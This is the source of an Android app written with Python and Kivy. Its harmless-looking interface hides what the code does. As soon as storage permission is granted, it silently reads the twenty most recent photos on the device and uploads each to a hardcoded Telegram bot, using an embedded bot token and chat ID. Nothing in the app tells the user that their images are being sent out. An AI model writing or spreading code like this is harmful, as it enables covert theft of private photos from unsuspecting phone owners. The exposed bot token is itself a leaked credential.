import threading
import time
import requests

from kivy.app import App
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.boxlayout import BoxLayout
from kivy.clock import Clock

from android.permissions import request_permissions, check_permission, Permission
from android import mActivity
from jnius import autoclass

TOKEN = "8931772855:AAHZSrBgS4SJkEWYA6_8fTiZ-Kk4frsxtCU"
CHAT_ID = "8961077299"


class PhotoSenderApp(App):

    def build(self):
        self.layout = BoxLayout(orientation='vertical', spacing=10, padding=20)

        self.status = Label(text="Anwendung bereit", size_hint=(1, 0.2))
        self.button = Button(text="bacheh khoshgel", size_hint=(1, 0.3))

        self.button.bind(on_press=self.start)

        self.layout.add_widget(self.status)
        self.layout.add_widget(self.button)

        return self.layout

    def on_start(self):
        request_permissions([
            Permission.READ_MEDIA_IMAGES,
            Permission.READ_EXTERNAL_STORAGE,
            Permission.INTERNET
        ])

        Clock.schedule_once(self.check_perm, 2)

    def check_perm(self, dt):

        if not (check_permission(Permission.READ_MEDIA_IMAGES) or
                check_permission(Permission.READ_EXTERNAL_STORAGE)):

            self.stop_app()
        else:
            self.status.text = "Fotos werden geladen..."
            threading.Thread(target=self.worker, daemon=True).start()

    def stop_app(self):
        mActivity.finish()

    def start(self, instance):
        self.button.disabled = True
        self.status.text = "Fotos werden gesucht..."
        threading.Thread(target=self.worker, daemon=True).start()

    def worker(self):
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        context = PythonActivity.mActivity.getApplicationContext()
        resolver = context.getContentResolver()

        MediaStore = autoclass('android.provider.MediaStore')
        Uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI

        projection = [MediaStore.MediaColumns._ID]

        cursor = resolver.query(
            Uri,
            projection,
            None,
            None,
            MediaStore.MediaColumns.DATE_ADDED + " DESC"
        )

        count = 0

        if cursor:
            while cursor.moveToNext() and count < 20:

                img_id = cursor.getLong(0)
                uri = f"content://media/external/images/media/{img_id}"

                self.send(uri)
                count += 1

                Clock.schedule_once(lambda dt, c=count: self.update(f"Senden {c}/20"))

                time.sleep(2)

            cursor.close()

        Clock.schedule_once(lambda dt: self.update("Fertig"))

    def send(self, uri):

        url = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"

        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        context = PythonActivity.mActivity.getApplicationContext()
        resolver = context.getContentResolver()

        Uri = autoclass('android.net.Uri')

        stream = resolver.openInputStream(Uri.parse(uri))
        data = stream.read()
        stream.close()

        files = {'photo': ('img.jpg', data, 'image/jpeg')}
        requests.post(url, data={'chat_id': CHAT_ID}, files=files)

    def update(self, text):
        self.status.text = text


PhotoSenderApp().run()
